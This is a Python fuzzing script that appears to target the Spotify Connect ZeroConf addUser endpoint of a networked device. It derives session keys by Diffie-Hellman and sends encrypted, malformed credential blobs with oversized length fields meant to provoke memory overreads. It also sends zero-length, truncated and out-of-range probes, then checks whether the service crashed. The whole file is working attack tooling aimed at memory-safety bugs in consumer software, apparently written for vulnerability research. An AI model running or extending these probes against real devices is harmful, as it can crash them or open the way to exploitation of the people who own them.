#!/usr/bin/env python3
"""Stage-1 fuzz v2: full param set (incl. length params), overread probes, liveness checks."""
import base64, hashlib, hmac, json, os, socket, sys, time, urllib.parse, urllib.request
from Crypto.Cipher import AES
sys.path.insert(0, 'scripts')
from stage1_zeroconf import DH_PRIME, DH_G

HOST = os.environ.get('ECHO_HOST', '192.0.2.109')
PORT = 4070

def enc_len(n):
    if n < 0x80: return bytes([n])
    return bytes([(n & 0x7f) | 0x80, (n >> 7) & 0xff])

def alive():
    try:
        s = socket.create_connection((HOST, PORT), timeout=3); s.close(); return True
    except Exception:
        return False

def craft(inner, username='fuzzuser', device_id=None, device_pub=None):
    priv = int.from_bytes(os.urandom(95), 'little')
    our_pub = pow(DH_G, priv, DH_PRIME)
    their_pub = int.from_bytes(base64.b64decode(device_pub), 'big')
    shared = pow(their_pub, priv, DH_PRIME)
    base_key = hashlib.sha1(shared.to_bytes(96, 'big')).digest()[:16]
    ck = hmac.new(base_key, b'checksum', hashlib.sha1).digest()
    ek = hmac.new(base_key, b'encryption', hashlib.sha1).digest()
    plaintext = base64.b64encode(inner)
    iv = os.urandom(16)
    ct = AES.new(ek[:16], AES.MODE_CTR, nonce=b'', initial_value=iv).encrypt(plaintext)
    mac = hmac.new(ck, ct, hashlib.sha1).digest()
    return {'action': 'addUser', 'userName': username, 'blob': base64.b64encode(iv+ct+mac).decode(),
            'blobLen': len(iv+ct+mac), 'userNameLen': len(username),
            'clientKey': base64.b64encode(our_pub.to_bytes(96, 'big')).decode(),
            'loginId': username, 'tokenType': 'accesstoken', 'tokenTypeLen': 11}

def send(p):
    body = urllib.parse.urlencode({k: v for k, v in p.items() if not k.startswith('_')})
    req = urllib.request.Request(f'http://{HOST}:{PORT}/spotifyConnect', method='POST', data=body.encode())
    req.add_header('Content-Type', 'application/x-www-form-urlencoded')
    try:
        with urllib.request.urlopen(req, timeout=8) as r:
            return r.status, r.read().decode('utf-8', 'replace')[:120]
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')[:120]
    except Exception as e:
        return None, f'(transport: {e})'

req = urllib.request.Request(f'http://{HOST}:{PORT}/spotifyConnect?action=getInfo')
info = json.loads(urllib.request.urlopen(req, timeout=5).read())
device_id, device_pub = info.get('deviceID', ''), info.get('publicKey', '')
print(f'alive before: {alive()}')

probes = [
    ('benign-32B',                     bytes([1]) + enc_len(5) + b'fuzzu' + b'\x01' + enc_len(1) + b'\x01' + enc_len(32) + b'\x00'*32),
    ('OVERREAD auth_len=32767',        bytes([1]) + enc_len(5) + b'fuzzu' + b'\x01' + enc_len(1) + b'\x01' + enc_len(32767) + b'\x00'*32),
    ('OVERREAD user_len=32767',        bytes([1]) + enc_len(32767) + b'fuzzu' + b'\x01' + enc_len(1) + b'\x01' + enc_len(32) + b'\x00'*32),
    ('OVERREAD auth_len=0x7FFF',       bytes([1]) + enc_len(5) + b'fuzzu' + b'\x01' + enc_len(1) + b'\x01' + enc_len(0x3FFF) + b'\x00'*32),
    ('auth_len=0',                     bytes([1]) + enc_len(5) + b'fuzzu' + b'\x01' + enc_len(1) + b'\x01' + enc_len(0)),
    ('user_len=0',                     bytes([1]) + enc_len(0) + b'\x01' + enc_len(1) + b'\x01' + enc_len(32) + b'\x00'*32),
    ('auth_type=0 (USER_PASS)',        bytes([1]) + enc_len(5) + b'fuzzu' + b'\x01' + enc_len(0) + b'\x01' + enc_len(16) + b'p@ssword12345678'),
    ('auth_type=19 (max enum)',        bytes([1]) + enc_len(5) + b'fuzzu' + b'\x01' + enc_len(19) + b'\x01' + enc_len(32) + b'\x00'*32),
    ('no-user-str (ver only+fields)',  bytes([1]) + b'\x01' + enc_len(1) + b'\x01' + enc_len(32) + b'\x00'*32),
    ('truncated-mid-field',            bytes([1]) + enc_len(5) + b'fuz'),
    ('AA-300B',                        bytes([1]) + enc_len(5) + b'fuzzu' + b'\x01' + enc_len(1) + b'\x01' + enc_len(300) + b'\xAA'*300),
]
print(f'alive: {alive()}')
for name, inner in probes:
    p = craft(inner, device_id=device_id, device_pub=device_pub)
    code, body = send(p)
    a = alive()
    flag = '  <== ANOMALY/SERVICE DIED' if (not a or (code and code not in (400, 500))) else ''
    print(f'[{name}] {code} {body}{flag}')
    if not a:
        print('service died — waiting for recovery...')
        for _ in range(8):
            time.sleep(5)
            if alive():
                print('  recovered'); break
print(f'alive after: {alive()}')
